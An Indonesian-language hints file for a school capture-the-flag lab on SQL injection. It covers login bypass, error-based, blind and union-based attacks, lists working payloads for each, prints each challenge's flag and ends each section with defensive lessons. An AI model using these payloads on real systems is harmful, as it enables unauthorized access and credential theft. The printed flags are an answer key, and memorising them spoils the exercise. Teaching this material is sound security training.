# Hints dan Pembelajaran - SQL Injection

## Login Bypass SQLi
**Deskripsi**: Melewati proses login tanpa tahu credential yang benar
**Cara Pendekatan**:
- Masukkan payload di form login (username/password)
- Coba payload `' OR '1'='1' --`
- Atau coba `' OR 1=1 --`
- Perhatikan apakah bisa melewati authentikasi

**Payload Umum**:
```sql
' OR '1'='1' --
' OR 1=1 --
' OR 'a'='a
admin'--
' UNION SELECT 1,2,3 --
```

**Contoh Query Sebelum dan Sesudah Injection**:
- Normal: `SELECT * FROM users WHERE username='input' AND password='input2'`
- After injection: `SELECT * FROM users WHERE username='' OR '1'='1' --' AND password='...'`
- Hasil: Mengembalikan semua record karena `'1'='1'` selalu benar

**Flag Challenge Ini**:
- `UKL2025TKJ{sql1_inj3cti0n_cl4ss1c}` (dalam tabel flag di database)

**Pembelajaran Keamanan**:
- Gunakan prepared statement atau parameterized query
- Jangan pernah gunakan string concatenation untuk query SQL
- Pastikan tidak menampilkan error database ke user

---

## Error-Based SQLi
**Deskripsi**: Eksploitasi error message untuk mendapatkan informasi struktur database
**Cara Pendekatan**:
- Masukkan karakter khusus seperti `'` atau `"`
- Lihat error message yang muncul
- Gunakan error untuk mendapatkan informasi struktur database
- Coba `1' ORDER BY 10 --` untuk mencari jumlah kolom

**Payload Umum**:
```sql
'
1'
"
1" 
1' ORDER BY 10 --
1' UNION SELECT 1,2,3 --
1' AND 1=0 UNION SELECT table_name, column_name FROM information_schema.columns --
```

**Flag Challenge Ini**:
- `UKL2025TKJ{3rr0r_b4s3d_1nj3cti0n}` (dalam tabel users di database)

**Pembelajaran Keamanan**:
- Jangan tampilkan error SQL ke user
- Gunakan error handling yang aman
- Implementasi prepared statement

---

## Blind SQLi
**Deskripsi**: Eksploitasi tanpa output langsung, hanya berdasarkan respons boolean atau waktu
**Cara Pendekatan**:
- Gunakan kondisi boolean untuk mendapatkan informasi
- Coba `' AND 1=1 --` dan `' AND 1=2 --` untuk melihat perbedaan
- Gunakan sleep() untuk time-based detection
- Enumerasi karakter per karakter

**Payload Umum**:
```sql
' AND 1=1 --
' AND 1=2 --
' AND SLEEP(5) --
' AND ASCII(SUBSTRING((SELECT database()),1,1))=117 --
' AND (SELECT LENGTH(database()))=8 --
```

**Contoh Enumerasi**:
- Cek apakah karakter pertama database adalah 'u': `' AND ASCII(SUBSTRING((SELECT database()),1,1))=117 --`
- Jika benar, lanjutkan ke karakter berikutnya

**Flag Challenge Ini**:
- `UKL2025TKJ{bl1nd_1nj3cti0n_m4st3r}` (dalam tabel secret_flag di database)

**Pembelajaran Keamanan**:
- Bahkan tanpa output langsung, aplikasi masih bisa dieksploitasi
- Gunakan prepared statement untuk mencegah semua bentuk SQLi
- Batasi informasi yang dikembalikan ke user

---

## Union-Based SQLi
**Deskripsi**: Menggabungkan hasil query dari tabel lain menggunakan UNION
**Cara Pendekatan**:
- Tentukan jumlah kolom dengan ORDER BY: `1' ORDER BY 10 --`
- Kurangi angka sampai error, untuk mengetahui jumlah kolom
- Gunakan UNION SELECT untuk mengambil data dari tabel lain
- Misalnya ambil username dan password dari tabel users

**Payload Umum**:
```sql
' ORDER BY 10 --
' ORDER BY 5 -- 
' ORDER BY 3 -- (ini berhasil, berarti 3 kolom)
' UNION SELECT 1,2,3 --
' UNION SELECT username,password FROM users --
' UNION SELECT table_name, table_schema, column_name FROM information_schema.columns --
```

**Flag Challenge Ini**:
- `UKL2025TKJ{un10n_s3l3ct_m4st3r}` (dalam tabel flag di database)

**Pembelajaran Keamanan**:
- Prepared statement mencegah semua bentuk SQLi
- Batasi hak akses database
- Input validation dan sanitization yang ketat